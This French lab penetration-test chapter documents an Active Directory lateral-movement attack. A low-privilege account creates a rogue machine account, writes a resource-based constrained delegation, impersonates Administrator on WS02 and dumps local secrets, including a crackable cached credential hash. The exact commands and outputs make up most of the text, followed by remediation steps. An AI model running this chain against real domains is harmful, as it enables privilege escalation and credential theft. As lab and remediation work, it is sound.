# Chapitre 7 — Mouvement latéral vers WS02 par RBCD

Menée depuis **KALI01** contre `pfa.local` en état `20-vulnerable` **déjà modifié
par le chapitre 6** (voir l'avertissement en tête de `06-acl/notes.md`), le
2026-12-22 à partir de 18:35 UTC.

**Compte de départ : `l.fontaine` / `Football1`**, obtenu en AS-REP sans aucun
identifiant préalable.

## Le mécanisme

La **délégation contrainte basée sur les ressources** (RBCD) inverse le sens de
la confiance Kerberos. Dans la délégation classique, c'est l'administrateur du
domaine qui déclare « ce service a le droit d'agir au nom d'autrui ». Avec le
RBCD, c'est **la machine cible** qui déclare « voici qui a le droit d'agir au
nom d'autrui *chez moi* », dans son attribut
`msDS-AllowedToActOnBehalfOfOtherIdentity`.

L'intention est saine : déléguer l'autorisation au propriétaire de la ressource
plutôt qu'à l'administrateur du domaine. Le défaut est que **quiconque peut
écrire cet attribut contrôle la machine** — et la reconnaissance du chapitre 6 a
montré que `l.fontaine`, via `GG_IT_Support`, peut l'écrire sur WS02.

## Traçabilité

| Pièce | Commande exacte | Machine | Horodatage |
|---|---|---|---|
| **`01-machine-account-quota.png`** | `bloodyAD --host 10.10.10.10 -d pfa.local -u l.fontaine -p 'Football1' get object 'DC=pfa,DC=local' --attr ms-DS-MachineAccountQuota` | KALI01 | 18:35 UTC |
| `02-addcomputer-evil.png` | `addcomputer.py -computer-name 'EVIL$' -computer-pass 'Evil-Lab-2026!' -dc-ip 10.10.10.10 pfa.local/l.fontaine:'Football1'` | KALI01 | 18:36 UTC |

## Le point de départ : `ms-DS-MachineAccountQuota: 10`

```
distinguishedName: DC=pfa,DC=local
ms-DS-MachineAccountQuota: 10
```

**C'est la valeur par défaut d'Active Directory, et c'est un finding à part
entière.** Elle autorise *tout utilisateur authentifié* — y compris une
alternante sans aucun privilège — à créer jusqu'à dix comptes machine dans
l'annuaire.

Un compte machine n'est pas un objet anodin : il possède un mot de passe, peut
s'authentifier en Kerberos, et peut se voir déléguer des droits. C'est
exactement ce qu'il faut comme point d'appui pour un RBCD.

Microsoft maintient cette valeur à 10 depuis Windows 2000 pour permettre aux
utilisateurs de joindre leur poste au domaine eux-mêmes. **Dans une entreprise
où les postes sont joints par l'équipe IT, elle n'a aucune justification et
devrait valoir `0`.**

## Création du compte machine

```
[*] Successfully added machine account EVIL$ with password Evil-Lab-2026!.
```

Aucune erreur, aucun privilège d'administration. `l.fontaine` possède désormais
un objet ordinateur dans l'annuaire, dont elle connaît le mot de passe — donc
une identité Kerberos qu'elle contrôle entièrement.

## Traçabilité (suite)

| Pièce | Commande exacte | Machine | Horodatage |
|---|---|---|---|
| `03-rbcd-impacket-echec-md4.png` | `rbcd.py -delegate-to 'WS02$' -delegate-from 'EVIL$' -action write ...` → **échec** | KALI01 | 18:38 UTC |
| `04-getst-echec-tgt-revoked.png` | `getST.py -spn cifs/WS02.pfa.local -impersonate Administrator ...` → **échec** | KALI01 | 18:39 UTC |
| `05-secretsdump-echec-rbcd-absent.png` | `secretsdump.py -k -no-pass WS02.pfa.local` → **échec** | KALI01 | 18:39 UTC |
| **`06-rbcd-write-et-getst-ws02.png`** | `bloodyAD ... add rbcd 'WS02$' 'EVIL$'`, puis `get object 'WS02$' --attr msDS-AllowedToActOnBehalfOfOtherIdentity`, puis `getST.py ...` | KALI01 | 18:41 UTC |
| **`07-secretsdump-ws02-et-sid-evil.png`** | `export KRB5CCNAME=...`, `secretsdump.py -k -no-pass WS02.pfa.local`, `bloodyAD ... get object 'EVIL$' --attr objectSid` | KALI01 | 18:42 UTC |

## Trois échecs instructifs avant la réussite

La première tentative a échoué sur **trois commandes d'affilée**, et la cause
tient dans la première. Un enchaînement d'erreurs n'a souvent qu'une seule
racine.

### 1. `rbcd.py` → `unsupported hash type MD4`

Impacket calcule le condensat NT avec MD4. Or **Ubuntu 24.04 embarque OpenSSL 3,
qui a retiré MD4 de son fournisseur par défaut.** Le chemin LDAP de `rbcd.py`
n'a pas de repli ; `addcomputer.py` avait pourtant réussi juste avant parce que
son chemin SMB en a un. **La délégation n'a donc jamais été écrite** — et les
deux erreurs suivantes en découlent mécaniquement.

### 2. `getST.py` → `KDC_ERR_TGT_REVOKED` au S4U2self

L'erreur tombe au **S4U2self**, pas au S4U2Proxy : le KDC rejette le TGT
*présenté*. Lequel ? Celui de `fantome` : la variable `KRB5CCNAME` pointait
encore sur `fantome.ccache` depuis l'épilogue Golden Ticket du chapitre 6.
Impacket lit cette variable en priorité, donc `getST.py` a présenté le ticket
forgé au lieu de demander un vrai TGT pour `EVIL$`.

> **Piège silencieux : une variable `KRB5CCNAME` oubliée détourne toutes les
> commandes Impacket suivantes.** Toujours `unset KRB5CCNAME` entre deux attaques
> Kerberos sans rapport.

Observation pour le rapport : le Golden Ticket de `fantome` passait un DCSync
mais échoue sur un S4U2self. Le contrôleur applique une validation plus stricte
sur les extensions S4U (contrôle `PAC_REQUESTOR`, KB5020805), qui exige cette
fois un compte demandeur réel.

### 3. `secretsdump.py` → sans RBCD écrit, rien à exploiter

Conséquence directe du point 1.

## La réussite : RBCD écrit avec `bloodyAD`

`bloodyAD` ne dépend pas d'OpenSSL pour son NTLM. Trois lignes à lire :

```
[!] No security descriptor has been returned, a new one will be created
[+] EVIL$ can now impersonate users on WS02$ via S4U2Proxy
```

**Confirmation directe de la reconnaissance :** en B7b, l'attribut RBCD de WS02
était *absent*. `bloodyAD` le redit — aucun descripteur, il en crée un.

Vérification du descripteur écrit (SDDL) :

```
msDS-AllowedToActOnBehalfOfOtherIdentity:
O:S-1-5-32-544 D:(A;OICI;CR;;;S-1-5-21-2665691676-3121967543-3179278900-1144)
```

| Partie | Sens |
|---|---|
| `O:S-1-5-32-544` | propriétaire = `BUILTIN\Administrators` |
| `A` | *Allow* |
| `OICI` | héritage objet + conteneur |
| `CR` | *Control Access* — le droit d'agir au nom d'autrui |
| `...-1144` | bénéficiaire, RID **1144** = `EVIL$` (confirmé par `07-...-sid-evil`) |

Puis le ticket, cette fois avec `KRB5CCNAME` purgé :

```
[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_WS02.pfa.local@PFA.LOCAL.ccache
```

La ligne `CCache file is not found` prouve que le `unset` a agi : Impacket
redemande un vrai TGT pour `EVIL$`, et la chaîne S4U se déroule entièrement.

## La preuve du mouvement latéral : `secretsdump.py` sur WS02

Ticket chargé, `secretsdump.py -k -no-pass WS02.pfa.local` rend les secrets
locaux de WS02 — **avec les seuls droits d'une alternante** :

- **base SAM locale** : `Administrator:500`, `Guest`, `DefaultAccount`,
  `WDAGUtilityAccount` ;
- **`$MACHINE.ACC`** : clés Kerberos et mot de passe du compte machine `WS02$` ;
- **LSA / NL$KM / DPAPI_SYSTEM** : clés de déchiffrement des secrets locaux ;
- surtout, un **condensat de connexion mis en cache** :

```
PFA.LOCAL/c.bernard:$DCC2$10240#c.bernard#6feb823b18546ec8dbb5858273929ba8:
(2026-12-22 13:14:33)
```

`c.bernard` est membre de `GG_IT_Admins` (relevé en reconnaissance). WS02 a
conservé en cache son dernier interactive logon. Ce condensat **MSCache v2** ne
rejoue pas tel quel, mais il est cassable hors ligne (hashcat `-m 2100`) — un
chemin supplémentaire vers un compte à privilèges, livré par le poste lui-même.

### Ce que cela alimente

- **tâche 3.7** : mouvement latéral prouvé, `l.fontaine` → `EVIL$` → WS02 ;
- **tâche 3.8** : le dump des secrets (SAM, LSA, `$MACHINE.ACC`) est la version
  « à distance par RBCD » de la récupération d'identifiants ; la version
  « LSASS sur la machine » reste à faire si le temps le permet.

## Correctifs attendus en phase 4

- **`ms-DS-MachineAccountQuota` à `0`** : c'est le correctif le plus rentable du
  laboratoire. Il ne casse rien si les postes sont joints par l'équipe IT, et il
  ferme à lui seul la majorité des chemins RBCD ;
- retirer le droit d'écriture de `GG_IT_Support` sur
  `msDS-AllowedToActOnBehalfOfOtherIdentity` de WS02 ;
- auditer périodiquement cet attribut sur l'ensemble des objets ordinateur : il
  est vide sur une machine normale, et sa seule présence mérite une alerte.
